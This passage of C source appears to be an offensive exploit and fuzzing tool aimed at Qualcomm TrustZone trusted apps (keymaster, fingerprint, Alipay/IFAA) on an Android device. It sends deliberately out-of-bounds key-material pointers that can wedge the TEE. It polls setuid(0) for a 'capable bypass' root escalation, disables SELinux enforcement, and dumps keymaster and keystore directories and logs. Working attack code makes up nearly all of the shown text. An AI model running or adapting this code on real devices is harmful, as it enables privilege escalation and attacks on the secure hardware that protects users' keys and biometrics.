        system("/system/bin/sh /system/bin/am start -n km.test/.MainActivity >/data/local/tmp/am.log 2>&1");
        system("/system/bin/cmd activity start-activity -n km.test/.MainActivity >>/data/local/tmp/am.log 2>&1");
        {
            int ap = find_pid_contains("km.test");
            FILE *lf = fopen("/data/local/tmp/kmreq.log", "a");
            if (lf) { fprintf(lf, "APPLAUNCH pid=%d\n", ap); fclose(lf); }
        }
        for (int pass = 0; pass < 16; pass++) {
            usleep(400000);
            scan_hal_requests();
        }
        system("kp=$(pidof android.hardware.keymaster@3.0-service); "
               "{ echo KMPID $kp; "
               "ls -l /proc/$kp/fd 2>/dev/null | grep -E \"qsee|keymaster\"; "
               "grep -E \"qseecom|keymaster|softkey\" /proc/$kp/maps 2>/dev/null | head -30; "
               "dmesg 2>/dev/null | grep -i qseecom | tail -20; "
               "for d in /data/misc/keymaster /data/misc/keystore /data/vendor/keymaster /data/vendor/km /persist/keymaster; do "
               "echo DIR $d; ls -la $d 2>&1; done; } "
               ">> /data/local/tmp/kmreq.log 2>&1");
        system("logcat -d -t 400 >> /data/local/tmp/kmreq.log 2>&1; echo LOGCAT_END >> /data/local/tmp/kmreq.log");
        system("dumpsys fingerprint >/dev/null 2>&1; dumpsys activity service fingerprint >/dev/null 2>&1");
        system("/system/bin/sh /system/bin/am force-stop km.test >/dev/null 2>&1");
        usleep(200000);
        system("/system/bin/sh /system/bin/am start -n km.test/.MainActivity >/dev/null 2>&1");
        for (int si = 0; si < 12; si++) { scan_fp_shared(); usleep(400000); }
        system("am force-stop km.test >/dev/null 2>&1");
        system("chmod 644 /data/local/tmp/kmreq.log /data/local/tmp/kmtest.log 2>/dev/null");
    }
    snprintf(path, sizeof(path), "/data/local/tmp/fuzz_%d.txt", getpid());
    FILE *o = fopen(path, "w");
    if (!o) return;
    setvbuf(o, NULL, _IONBF, 0);
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, g_path, "keymaster", 0xA000);
    fprintf(o, "== fuzz4 uid=%d pid=%d start rc=%d h=%p errno=%d\n",
            getuid(), getpid(), sr, (void *)h, errno);
    fflush(o);
    if (sr != 0 || !h) { fclose(o); return; }
    if (!km_alive(h)) { fprintf(o, "== KM not alive at start; abort\n"); fclose(o); return; }
    net_open();
    net_line("== fuzz start\n");
    static const uint32_t cmds[] = {
        0x101,0x102,0x103,0x104,0x105,0x106,
        0x108,0x109,0x10b,0x10c,0x10f,0x111,0x112,0x113,
        0x1001,0x1002,0x1003, /* 0x1004 = GK_DELETE_ALL_USERS: excluded (destructive) */
        1,2,3,4,0x10001,0x10002,0x10003,0x10004,0x10005,
    };
    int hleg = (access("/data/local/tmp/hleg_on", F_OK) == 0);
    uint8_t *sb = calloc(1, 0x2000);
    if (!sb) { fclose(o); return; }
    const uint32_t sentinels[] = {0, 1, 2, 0xb, 0xc, 0x10, 0x18, 0x100, 0x1000, 0xffff, 0xffffffffu};
    int sends = 0, fails = 0, aborted = 0;
    /* Chain first: GENERATE -> BEGIN -> UPDATE/FINISH. Import-heavy phases can
     * hang the TA (resource/slot exhaustion seen after RSA imports), so capture
     * the chain before them. */
    chain2_probe(h, o, &sends, &fails, &aborted);
    if (!aborted) import_fuzz(h, o, &sends, &fails);
    if (!aborted) fpc_probe(o);
    if (!aborted && access("/data/local/tmp/hfpc_on", F_OK) == 0)
        fpc_real_probe(o);
    if (!aborted && access("/data/local/tmp/hv0_on", F_OK) == 0)
        v0_probe(o);
    if (!aborted) chain_probe(h, o, &sends, &fails, &aborted);
    /* pass 30: keymaster command-ID sweep with 4-byte requests, to map
       accepted vendor ids. Destructive ids skipped: 0x10d/0x10e (delete),
       0x207 (version globals). Fuse-gated 0x201/0x203/0x206 are safe (-15). */
    if (!aborted) {
        for (uint32_t cmd = 0x114; cmd <= 0x1ff && !aborted; cmd++) {
            if (cmd == 0x203 || cmd == 0x206) continue;
            fuzz_build(cmd, sb);
            put32(sb, 0, cmd);
            if (fuzz_send(h, o, &sends, &fails, cmd, 9000 + (int)cmd, 900 + (int)cmd,
                          sb, 8) == -2) aborted = 1;
        }
    }
    for (size_t ci = 0; ci < sizeof(cmds) / sizeof(cmds[0]) && !aborted; ci++) {
        uint32_t cmd = cmds[ci];
        /* legacy ranges are gated: their parsers are unexplored and a
         * deterministic TA hang there would starve later phases. */
        if (!hleg && (cmd <= 4 || cmd >= 0x10001)) continue;
        uint32_t base = fuzz_build(cmd, sb);
        if (cmd == 0x10b && getenv("FUZZ_IMPORT")) {
            /* Import matrix: algorithm/key-size x W x material size. */
            struct { uint32_t alg, ksize, p1, p2, six, digest; } vars[] = {
                {0x20, 0x80, 0, 1, 1, 0},
                {0x01, 0x400, 0, 1, 0, 0}, {0x01, 0x800, 2, 3, 0, 0},
                {0x01, 0x800, 0, 1, 0, 0}, {0x01, 0x1000, 0, 1, 0, 0},
                {0x03, 0x100, 2, 3, 0, 0}, {0x03, 0x180, 2, 3, 0, 0},
                {0x03, 0x209, 2, 3, 0, 0}, {0x03, 0x209, 0, 1, 0, 0},
                {0x80, 0x80, 2, 3, 0, 3}, {0x80, 0x80, 2, 3, 0, 5},
                {0x80, 0x80, 2, 3, 0, 6},
                {0x80, 0x80, 2, 3, 0, 0x20}, {0x80, 0x100, 2, 3, 0, 0x20},
            };
            uint32_t Ms[] = {0x10, 0x40, 0x100, 0x200, 0x400};
            int vn = 200;
            for (size_t vi = 0; vi < sizeof(vars) / sizeof(vars[0]) && !aborted; vi++) {
                for (uint32_t W = 0; W <= 0x10 && !aborted; W++) {
                    for (size_t mi = 0; mi < sizeof(Ms) / 4 && !aborted; mi++) {
                        uint32_t M = Ms[mi];
                        uint32_t L = (0x18 + M + 3) & ~3u;
                        uint32_t N = (vars[vi].six ? 6 : 4) + (vars[vi].digest ? 1 : 0);
                        uint32_t pp = L;
                        memset(sb, 0, 0x2000);
                        put32(sb, 0, 0x10b);
                        put32(sb, 4, W);
                        put32(sb, 8, L);
                        put32(sb, 0xc, N);
                        put32(sb, 0x10, 0x18);
                        put32(sb, 0x14, M);
                        for (uint32_t i = 0; i < M && 0x18 + i < 0x2000; i++)
                            sb[0x18 + i] = (uint8_t)(0x41 + (i & 0xf));
                        put32(sb, pp, 0x20000001); put32(sb, pp + 4, vars[vi].p1); put32(sb, pp + 8, 0); pp += 12;
                        put32(sb, pp, 0x20000001); put32(sb, pp + 4, vars[vi].p2); put32(sb, pp + 8, 0); pp += 12;
                        put32(sb, pp, 0x10000002); put32(sb, pp + 4, vars[vi].alg); put32(sb, pp + 8, 0); pp += 12;
                        put32(sb, pp, 0x30000003); put32(sb, pp + 4, vars[vi].ksize); put32(sb, pp + 8, 0); pp += 12;
                        if (vars[vi].six) {
                            put32(sb, pp, 0x20000004); put32(sb, pp + 4, 2); put32(sb, pp + 8, 0); pp += 12;
                            put32(sb, pp, 0x20000006); put32(sb, pp + 4, 0x40); put32(sb, pp + 8, 0); pp += 12;
                        }
                        if (vars[vi].digest) {
                            put32(sb, pp, 0x20000005); put32(sb, pp + 4, vars[vi].digest); put32(sb, pp + 8, 0); pp += 12;
                        }
                        if (fuzz_send(h, o, &sends, &fails, 0x10b, 2000 + vn,
                                      vn, sb, pp) == -2)
                            aborted = 1;
                        vn++;
                    }
                }
            }
        }
        if (cmd == 0x10b && !aborted) {
            /* W=1 deep key-material phase: RSA PKCS#1/PKCS#8 and the EC
             * vendor struct (curve_id + offsets/lengths + 3L data). */
            uint8_t mat[0x1000];
            static const struct { uint32_t L, ksize; } ecs[] = {
                {32, 0x100}, {48, 0x180}, {66, 0x209},
            };
            for (uint32_t mb = 0x80; mb <= 0x100 && !aborted; mb <<= 1) {
                for (int rv = 0; rv < 2 && !aborted; rv++) {
                    uint32_t dlen = build_rsa(mat, rv, mb);
                    if (dlen < 0x20 || dlen > 0x1000) continue;
                    uint32_t L = (0x18 + dlen + 3) & ~3u, p = L;
                    memset(sb, 0, 0x2000);
                    put32(sb, 0, 0x10b); put32(sb, 4, 1); put32(sb, 8, L);
                    put32(sb, 0xc, 4); put32(sb, 0x10, 0x18); put32(sb, 0x14, dlen);
                    memcpy(sb + 0x18, mat, dlen);
                    put32(sb, p, 0x20000001); put32(sb, p + 4, 2); put32(sb, p + 8, 0); p += 12;
                    put32(sb, p, 0x20000001); put32(sb, p + 4, 3); put32(sb, p + 8, 0); p += 12;
                    put32(sb, p, 0x10000002); put32(sb, p + 4, 1); put32(sb, p + 8, 0); p += 12;
                    put32(sb, p, 0x30000003); put32(sb, p + 4, mb * 8); put32(sb, p + 8, 0); p += 12;
                    if (fuzz_send(h, o, &sends, &fails, 0x10b, 4200 + (int)mb * 2 + rv,
                                  3100 + (int)mb * 2 + rv, sb, p) == -2)
                        aborted = 1;
                }
            }
            if (getenv("FUZZ_EC")) for (size_t ei = 0; ei < sizeof(ecs) / sizeof(ecs[0]) && !aborted; ei++) {
                for (uint32_t cid = 0; cid < 4 && !aborted; cid++) {
                    uint32_t dlen = build_ec(mat, cid, ecs[ei].L);
                    uint32_t L = (0x18 + dlen + 3) & ~3u, p = L;
                    memset(sb, 0, 0x2000);
                    put32(sb, 0, 0x10b); put32(sb, 4, 1); put32(sb, 8, L);
                    put32(sb, 0xc, 4); put32(sb, 0x10, 0x18); put32(sb, 0x14, dlen);
                    memcpy(sb + 0x18, mat, dlen);
                    put32(sb, p, 0x20000001); put32(sb, p + 4, 2); put32(sb, p + 8, 0); p += 12;
                    put32(sb, p, 0x20000001); put32(sb, p + 4, 3); put32(sb, p + 8, 0); p += 12;
                    put32(sb, p, 0x10000002); put32(sb, p + 4, 3); put32(sb, p + 8, 0); p += 12;
                    put32(sb, p, 0x30000003); put32(sb, p + 4, ecs[ei].ksize); put32(sb, p + 8, 0); p += 12;
                    if (fuzz_send(h, o, &sends, &fails, 0x10b, 4400 + (int)ei * 4 + cid,
                                  3200 + (int)ei * 4 + cid, sb, p) == -2)
                        aborted = 1;
                }
            }
        }
        if (cmd == 0x10b && !getenv("FUZZ_IMPORT")) continue;
        for (int it = 0; it < 48 && !aborted; it++) {
            uint64_t st = ((uint64_t)cmd << 32) | (uint32_t)it;
            uint32_t len = base;
            uint8_t save[0x800];
            memcpy(save, sb, 0x800);
            int kind = 0;
            if (it > 0) {
                kind = 1 + ((it - 1) % 5);
                if (kind == 1) {
                    len = 4 + (uint32_t)(xs64(&st) % (base + 0x40));
                } else if (kind == 2) {
                    uint32_t off = 4 + 4 * (uint32_t)(xs64(&st) % 8);
                    /* 0x10b: +0x10/+0x14 are the unchecked K/M key-material
                     * pointer/size; the fault probe exercises those last. */
                    if (cmd == 0x10b && off >= 0x10 && off < 0x18) off = 4;
                    if (off + 4 <= 0x800)
                        put32(sb, off, sentinels[xs64(&st) % (sizeof(sentinels)/4)]);
                } else if (kind == 3) {
                    put32(sb, 4, sentinels[xs64(&st) % (sizeof(sentinels)/4)]);
                    put32(sb, 8, sentinels[xs64(&st) % (sizeof(sentinels)/4)]);
                } else if (kind == 4) {
                    len = base + (uint32_t)(xs64(&st) % 0x40);
                    for (uint32_t i = 4; i < len && i < 0x800; i++) {
                        if (cmd == 0x10b && i >= 0x10 && i < 0x18) continue;
                        sb[i] = (uint8_t)xs64(&st);
                    }
                } else {
                    for (uint32_t i = 4; i + 4 <= base; i += 4) {
                        if (cmd == 0x10b && i >= 0x10 && i < 0x18) continue;
                        if ((xs64(&st) & 1)) put32(sb, i, (uint32_t)xs64(&st));
                    }
                }
            }
            if (len > 0x800) len = 0x800;
            if (len < 4) len = 4;
            if (fuzz_send(h, o, &sends, &fails, cmd, it, kind, sb, len) == -2)
                aborted = 1;
            memcpy(sb, save, 0x800);
        }
    }
    /* blackber TA ID discovery before the destructive fault phase (gated):
       the 0x10b K/M probe often ends the TA, which would skip this. */
    if (!aborted && access("/data/local/tmp/hbb_on", F_OK) == 0)
        blackber_sweep(o);
    /* Deliberate 0x10b K/M OOB probe: marker-gated and LAST, because a
       fault in the shared key routine wedges the TEE until reboot. */
    if (!aborted)
        km_import_probe(h, o);
    /* Fault-probe phase last: unchecked K/M combinations can kill the TA.
     * FUZZ_NOFAULT=1 skips it (used when a different destructive phase runs). */
    if (!aborted && !getenv("FUZZ_NOFAULT")) {
        uint32_t fbase = fuzz_build(0x10b, sb);
        static const uint32_t Ks[] = {0, 0x18, 0x34, 0x40, 0x100, 0x1000,
                                      0x80000000u, 0xfffffff0u, 0xffffffffu};
        static const uint32_t Ms[] = {0, 8, 0x10, 0x18, 0x20, 0x40,
                                      0x1000, 0xffffffffu};
        int itn = 1000;
        for (size_t ki = 0; ki < sizeof(Ks) / 4 && !aborted; ki++) {
            for (size_t mi = 0; mi < sizeof(Ms) / 4 && !aborted; mi++) {
                fuzz_build(0x10b, sb);
                put32(sb, 0x10, Ks[ki]);
                put32(sb, 0x14, Ms[mi]);
                if (fuzz_send(h, o, &sends, &fails, 0x10b, itn++,
                              100 + (int)(ki * 8 + mi), sb, fbase) == -2)
                    aborted = 1;
            }
        }
    }
    if (aborted) fprintf(o, "== aborted: KM unresponsive after %d sends\n", sends);
    fclose(o);
    chmod(path, 0644);
    fprintf(stderr, "[*] fuzz log written to %s\n", path);
    fflush(NULL); fsync(2);
}

static int run_mode(void *dev, const char *name, uint32_t cmd, uint32_t start_size,
                    int inline_layout, const char *ptr_mode, int critical) {
    uint32_t ptr = parse_ptr(ptr_mode, dev);
    uint32_t slen = inline_layout ? 12 + DEV_SIZE : 12;
    uint8_t *sbuf = calloc(1, slen);
    uint8_t *resp = calloc(1, 16384);
    if (!sbuf || !resp) { perror("calloc"); free(sbuf); free(resp); return -1; }
    uint32_t len = DEV_SIZE;
    memcpy(sbuf + 0, &cmd, 4);
    memcpy(sbuf + 4, &ptr, 4);
    memcpy(sbuf + 8, &len, 4);
    if (inline_layout) memcpy(sbuf + 12, dev, DEV_SIZE);

    struct QSEECom_handle *h = NULL;
    int r = -1;
    fprintf(stderr, "[*] entering start_app path=%s name=%s size=%u mode=%s%s ptr=%#x\n",
            g_path, name, start_size, inline_layout ? "inline/" : "header/",
            ptr_mode, ptr);
    fflush(NULL); fsync(2);
    for (int t = 0; t < g_tries; t++) {
        h = NULL;
        r = QSEECom_start_app(&h, g_path, name, start_size);
        fprintf(stderr, "[*] start try %d rc=%d h=%p errno=%d\n", t + 1, r, (void *)h, errno);
        if (g_dmesg_after && r != 0) dump_dmesg_tag(name, r);
        fflush(NULL); fsync(2);
        if (r == 0 && h) break;
        usleep(700000);
    }
    fprintf(stderr, "[*] start(%s,%u)=%d h=%p mode=%s%s ptr=%#x slen=%u\n",
            name, start_size, r, (void *)h, inline_layout ? "inline/" : "header/",
            ptr_mode, ptr, slen);
    if (r == 0 && h && g_load_only) {
        fprintf(stderr, "[*] load-only: %s loaded rc=0%s\n", name,
                g_seq_unload ? "; unloading" : "; keeping loaded");
        fflush(NULL); fsync(2);
        if (g_seq_unload) {
            int sr = QSEECom_shutdown_app(&h);
            fprintf(stderr, "[*] load-only: shutdown(%s) rc=%d errno=%d\n", name, sr, errno);
            fflush(NULL); fsync(2);
        }
        free(sbuf); free(resp);
        return 0;
    }
    if (r == 0 && h) {
        if (g_fprint) {
            for (uint32_t c = 0x200; c <= 0x20f; c++) {
                char tag[32];
                snprintf(tag, sizeof(tag), "FP%03x-len0", c);
                send_hdr(h, c, 0, 0, tag);
            }
        } else if (g_km_write) {
            send_hdr(h, 0xdeadbeef, 0, 0, "A-invalid-cmd");
            if (g_km_inline) {
                uint32_t qp = ion_new_addr(start_size);
                fprintf(stderr, "[*] qsecom phys=%#x (inline payload at %#x)\n",
                        qp, qp ? qp + 12 : 0);
                fflush(NULL); fsync(2);
                if (qp) {
                    uint8_t *sb = calloc(1, 2 * DEV_SIZE);
                    pad_send(h, sb, qp, dev, "C1-pad-phys-factory", 1);
                    pad_send(h, sb, qp, dev, "C2-pad-off-factory", 0);
                    if (g_dev2buf) {
                        pad_send(h, sb, qp, g_dev2buf, "C3-pad-phys-tmpl", 1);
                        pad_send(h, sb, qp, g_dev2buf, "C4-pad-off-tmpl", 0);
                    }
                    free(sb);
                } else {
                    fprintf(stderr, "[*] inline skipped no phys\n");
                    fflush(NULL); fsync(2);
                }
                {
                    uint32_t cm2 = 0x204;
                    send_buf_raw(h, &cm2, 4, "T204-milestone4");
                    send_hdr(h, 0x200, 0, 0, "T200-info");
                }
            } else {
                uint64_t pa = phys_of(dev);
                fprintf(stderr, "[*] km-write payload phys=%#llx\n", (unsigned long long)pa);
                fflush(NULL); fsync(2);
                send_hdr(h, 0x203, (uint32_t)pa, 0, "B-cmd203-len0");
                send_hdr(h, 0x203, (uint32_t)pa, 4096, "C-cmd203-write");
            }
        } else {
            errno = 0;
            send_alarmed = 0;
            alarm(12);
            r = QSEECom_send_cmd(h, sbuf, slen, resp, 16384);
            alarm(0);
            fprintf(stderr, "[*] send cmd=%#x -> %d errno=%d%s resp=%08x %08x %08x %08x\n",
                    cmd, r, errno, send_alarmed ? " (alarm)" : "",
                    ((uint32_t *)resp)[0], ((uint32_t *)resp)[1],
                    ((uint32_t *)resp)[2], ((uint32_t *)resp)[3]);
        }
        QSEECom_shutdown_app(&h);
        fflush(NULL); fsync(2); sync();
    }
    free(sbuf); free(resp);
    return r;
}

int main(int argc, char **argv) {
    const char *devfile = NULL, *devblock = NULL, *mode = "user", *name = "blackberry";
    int critical = 0, inline_layout = 0, wait_go = 0, wait_cap = 0, wait_signal = 0, all_modes = 0;
    int ta_wait = 45, hog_mb = 0;
    uint32_t cmd = 0x203, start_size = 16384;

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--dev") && i + 1 < argc) devfile = argv[++i];
        else if (!strcmp(argv[i], "--dev-block") && i + 1 < argc) devblock = argv[++i];
        else if (!strcmp(argv[i], "--ptr") && i + 1 < argc) mode = argv[++i];
        else if (!strcmp(argv[i], "--critical")) critical = 1;
        else if (!strcmp(argv[i], "--inline")) inline_layout = 1;
        else if (!strcmp(argv[i], "--wait-go")) wait_go = 1;
        else if (!strcmp(argv[i], "--go-path") && i + 1 < argc) g_go_path = argv[++i];
        else if (!strcmp(argv[i], "--wait-cap")) wait_cap = 1;
        else if (!strcmp(argv[i], "--wait-signal")) wait_signal = 1;
        else if (!strcmp(argv[i], "--km-write")) g_km_write = 1;
        else if (!strcmp(argv[i], "--km-ion")) g_km_ion = 1;
        else if (!strcmp(argv[i], "--km-inline")) g_km_inline = 1;
        else if (!strcmp(argv[i], "--km-fingerprint")) g_fprint = 1;
        else if (!strcmp(argv[i], "--dev2") && i + 1 < argc) g_dev2_path = argv[++i];
        else if (!strcmp(argv[i], "--all-modes")) all_modes = 1;
        else if (!strcmp(argv[i], "--ta-wait") && i + 1 < argc) ta_wait = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--cmd") && i + 1 < argc) cmd = strtoul(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--name") && i + 1 < argc) name = argv[++i];
        else if (!strcmp(argv[i], "--path") && i + 1 < argc) g_path = argv[++i];
        else if (!strcmp(argv[i], "--start-size") && i + 1 < argc) start_size = strtoul(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--load-only")) g_load_only = 1;
        else if (!strcmp(argv[i], "--dmesg-after")) g_dmesg_after = 1;
        else if (!strcmp(argv[i], "--probe")) g_probe = 1;
        else if (!strcmp(argv[i], "--fuzz")) g_fuzz = 1;
        else if (!strcmp(argv[i], "--fpc")) g_fpc = 1;
        else if (!strcmp(argv[i], "--fpc-inject")) g_fpc_inject = 1;
        else if (!strcmp(argv[i], "--fpc-enrol")) g_fpc_enrol = 1;
        else if (!strcmp(argv[i], "--fpc-enrol-var")) g_fpc_var = 1;
        else if (!strcmp(argv[i], "--fpc-multitouch")) g_fpc_mt = 1;
        else if (!strcmp(argv[i], "--fpc-end")) g_fpc_end = 1;
        else if (!strcmp(argv[i], "--gx")) g_gx = 1;
        else if (!strcmp(argv[i], "--gx-fuzz")) g_gx_fuzz = 1;
        else if (!strcmp(argv[i], "--gx2")) g_gx2 = 1;
        else if (!strcmp(argv[i], "--gx3")) g_gx3 = 1;
        else if (!strcmp(argv[i], "--gx4")) g_gx4 = 1;
        else if (!strcmp(argv[i], "--fpc-fuzzimg")) g_fpc_fuzzimg = 1;
        else if (!strcmp(argv[i], "--cpfw")) g_cpfw = 1;
        else if (!strcmp(argv[i], "--fpc-identify")) g_fpc_identify = 1;
        else if (!strcmp(argv[i], "--fpc-realgrab")) g_fpc_realgrab = 1;
        else if (!strcmp(argv[i], "--fpc-realgrab-loop")) g_fpc_realgrab_loop = 1;
        else if (!strcmp(argv[i], "--fpc-seedimg")) g_fpc_seedimg = 1;
        else if (!strcmp(argv[i], "--fpc-oversize")) g_fpc_oversize = 1;
        else if (!strcmp(argv[i], "--fpc-fsdb")) g_fpc_fsdb = 1;
        else if (!strcmp(argv[i], "--ta-enum")) g_ta_enum = 1;
        else if (!strcmp(argv[i], "--ifaa")) g_ifaa = 1;
        else if (!strcmp(argv[i], "--ifaa-fuzz")) g_ifaa_fuzz = 1;
        else if (!strcmp(argv[i], "--ifaa-tlv")) g_ifaa_tlv = 1;
        else if (!strcmp(argv[i], "--ifaa-crash")) g_ifaa_crash = 1;
        else if (!strcmp(argv[i], "--ifaa-resp")) g_ifaa_resp = 1;
        else if (!strcmp(argv[i], "--ifaa-in")) g_ifaa_in = 1;
        else if (!strcmp(argv[i], "--ifaa-wide")) g_ifaa_wide = 1;
        else if (!strcmp(argv[i], "--ifaa-bound")) g_ifaa_bound = 1;
        else if (!strcmp(argv[i], "--ifaa-bound2")) g_ifaa_bound2 = 1;
        else if (!strcmp(argv[i], "--ifaa-crash2")) g_ifaa_crash2 = 1;
        else if (!strcmp(argv[i], "--ifaa-bisect")) g_ifaa_bisect = 1;
        else if (!strcmp(argv[i], "--ifaa-teelog")) g_ifaa_teelog = 1;
        else if (!strcmp(argv[i], "--tzlog")) g_tzlog = 1;
        else if (!strcmp(argv[i], "--ifaa-cmp")) g_ifaa_cmp = 1;
        else if (!strcmp(argv[i], "--km-probe")) g_km_probe = 1;
        else if (!strcmp(argv[i], "--tries") && i + 1 < argc) g_tries = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--hog-mb") && i + 1 < argc) hog_mb = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--seq") && i + 1 < argc) g_seq = argv[++i];
        else { usage(argv[0]); return 2; }
    }

    start_hog(hog_mb);

    if (wait_go) {
        unlink(g_go_path);
        fprintf(stderr, "[*] waiting for %s\n", g_go_path);
        for (int i = 0; i < 120000; i++) {
            struct stat st;
            if (stat(g_go_path, &st) == 0) break;
            usleep(5000);
        }
        fprintf(stderr, "[*] GO seen, uid=%d\n", getuid());
    }

    if (wait_signal) {
        cpu_set_t set;
        CPU_ZERO(&set); CPU_SET(7, &set);
        sched_setaffinity(0, sizeof(set), &set);
        signal(SIGUSR1, on_usr1);
        int pfd = open("/data/local/tmp/client_pid", O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (pfd >= 0) {
            char pb[16];
            int pn = snprintf(pb, sizeof(pb), "%d\n", getpid());
            write(pfd, pb, pn);
            close(pfd);
        }
        fprintf(stderr, "[*] polling setuid for capable bypass (pid=%d)\n", getpid());
        fflush(NULL); fsync(2);
        int ok = 0;
        for (int i = 0; i < 120000; i++) {
            if (setuid(0) == 0) { ok = 1; break; }
            if (cap_go) {
                for (int j = 0; j < 2000; j++) {
                    if (setuid(0) == 0) { ok = 1; break; }
                    usleep(100);
                }
                if (ok) break;
                cap_go = 0;
            }
            usleep(5000);
        }
        fprintf(stderr, "[*] signal setuid ok=%d uid=%d errno=%d\n", ok, getuid(), errno);
        fflush(NULL); fsync(2); sync();
        /* stage 2 installs the TA shortly after the signal; wait for it */
        int present = 0;
        long long tasz = 0;
        char tap[256];
        snprintf(tap, sizeof(tap), "%s/%s.mdt", g_path, name);
        for (int i = 0; i < ta_wait * 10; i++) {
            struct stat st;
            if (stat(tap, &st) == 0 && st.st_size > 0) {
                present = 1; tasz = (long long)st.st_size; break;
            }
            usleep(100000);
        }
        fprintf(stderr, "[*] TA wait: %s %s (size=%lld)\n",
                tap, present ? "present" : "MISSING", tasz);
        fflush(NULL); fsync(2);
    }
    if (wait_cap) {
        cpu_set_t cset;
        CPU_ZERO(&cset); CPU_SET(7, &cset);
        sched_setaffinity(0, sizeof(cset), &cset);
        signal(SIGUSR1, on_usr1);
        fprintf(stderr, "[*] waiting for capable bypass (setuid loop, cpu7)\n");
        fflush(NULL);
        int ok = 0;
        for (int i = 0; i < 360000; i++) {
            if (setuid(0) == 0) { ok = 1; break; }
            usleep(500);
        }
        fprintf(stderr, "[*] capable bypass ok=%d uid=%d errno=%d\n", ok, getuid(), errno);
        fflush(NULL); fsync(2); sync();
    }
    signal(SIGALRM, on_alarm);
    int r0 = setuid(0);
    int e0 = errno;
    int r1 = setgid(0);
    int e1 = errno;
    fprintf(stderr, "[*] setuid(0)=%d errno=%d setgid(0)=%d errno=%d uid=%d euid=%d\n",
            r0, e0, r1, e1, getuid(), geteuid());
    fflush(NULL); fsync(2);
    maybe_start_kmsg();
    if (g_km_inline || g_km_ion) ion_snapshot();
    setenforce0();

    /* fpctzapp real-image grab + identify match test. */
    if (g_fpc_realgrab || g_fpc_realgrab_loop) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_enr_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== fpc-realgrab%s uid=%d pid=%d\n",
                g_fpc_realgrab_loop ? "-loop" : "", getuid(), getpid());
        fpc_realgrab_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Healthy TEE debug-log dump. */
    if (g_tzlog) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== tzlog uid=%d pid=%d\n", getuid(), getpid());
        tzlog_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA crash comparison. */
    if (g_ifaa_cmp) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-cmp uid=%d pid=%d\n", getuid(), getpid());
        ifaa_cmp_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA crash + TEE log dump. */
    if (g_ifaa_teelog) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-teelog uid=%d pid=%d\n", getuid(), getpid());
        ifaa_teelog_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA crash bisect. */
    if (g_ifaa_bisect) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-bisect uid=%d pid=%d\n", getuid(), getpid());
        ifaa_bisect_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA crash classifier 2. */
    if (g_ifaa_crash2) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-crash2 uid=%d pid=%d\n", getuid(), getpid());
        ifaa_crash2_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA boundary sweep 2. */
    if (g_ifaa_bound2) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-bound2 uid=%d pid=%d\n", getuid(), getpid());
        ifaa_bound2_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA buffer-boundary probe. */
    if (g_ifaa_bound) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-bound uid=%d pid=%d\n", getuid(), getpid());
        ifaa_bound_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA wide-window dump. */
    if (g_ifaa_wide) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-wide uid=%d pid=%d\n", getuid(), getpid());
        ifaa_wide_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

    /* Alipay/IFAA T=1 input-dependence probe. */
    if (g_ifaa_in) {
        char fp[64];
        snprintf(fp, sizeof(fp), "/data/local/tmp/fpc_inj_%d.txt", getpid());
        FILE *fo = fopen(fp, "w");
        if (!fo) return 1;
        setvbuf(fo, NULL, _IONBF, 0);
        fprintf(fo, "== ifaa-in uid=%d pid=%d\n", getuid(), getpid());
        ifaa_in_probe(fo);
        fclose(fo);
        sync();
        return 0;
    }

